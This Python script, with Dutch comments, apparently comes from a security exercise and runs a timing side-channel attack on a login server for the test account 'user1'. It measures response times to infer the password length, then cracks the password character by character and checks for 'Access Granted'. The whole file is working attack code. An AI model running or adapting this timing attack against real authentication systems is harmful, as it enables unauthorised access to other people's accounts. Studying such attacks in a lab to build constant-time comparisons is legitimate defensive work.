"""
Test van het crack algoritme op één gebruiker (user1)
"""
from client import call_server
import time
import string

CHARS = string.ascii_lowercase + string.digits

def measure_response_time(username, password, samples=3):
    times = []
    for _ in range(samples):
        start = time.time()
        result = call_server(username, password)
        elapsed = (time.time() - start) * 1000
        times.append(elapsed)
    return sum(times) / len(times), result

print("Testing crack algorithm on user1 (password: 'abcd')")
print("="*60)

username = 'user1'

# Stap 1: Bepaal lengte
print("\nStap 1: Bepaal lengte")
length_timings = []
for length in range(4, 10):
    test_pwd = 'x' * length
    avg_time, result = measure_response_time(username, test_pwd, samples=2)
    length_timings.append((length, avg_time))
    print(f"  Lengte {length}: {avg_time:.2f}ms")

length_timings.sort(key=lambda x: x[1], reverse=True)
best_length = length_timings[0][0]
print(f"\n→ Beste lengte: {best_length}")

# Stap 2: Kraak karakters
print("\nStap 2: Kraak karakter voor karakter")
cracked = ""

for position in range(best_length):
    print(f"\nPositie {position + 1}:")
    timings = []
    
    for char in CHARS:
        remaining = best_length - len(cracked) - 1
        test_pwd = cracked + char + ('x' * remaining)
        avg_time, _ = measure_response_time(username, test_pwd, samples=2)
        timings.append((char, avg_time))
    
    timings.sort(key=lambda x: x[1], reverse=True)
    best_char = timings[0][0]
    
    print(f"  Top 5:")
    for i, (c, t) in enumerate(timings[:5], 1):
        marker = " ←" if c == best_char else ""
        print(f"    {i}. '{c}': {t:.2f}ms{marker}")
    
    cracked += best_char
    print(f"  → '{cracked}'")

print(f"\n{'='*60}")
print(f"Gekraakt wachtwoord: '{cracked}'")

# Verify
_, result = measure_response_time(username, cracked, samples=3)
print(f"Verificatie: {result}")

if "Access Granted" in str(result):
    print("✓ SUCCESS!")
else:
    print("✗ FAILED")
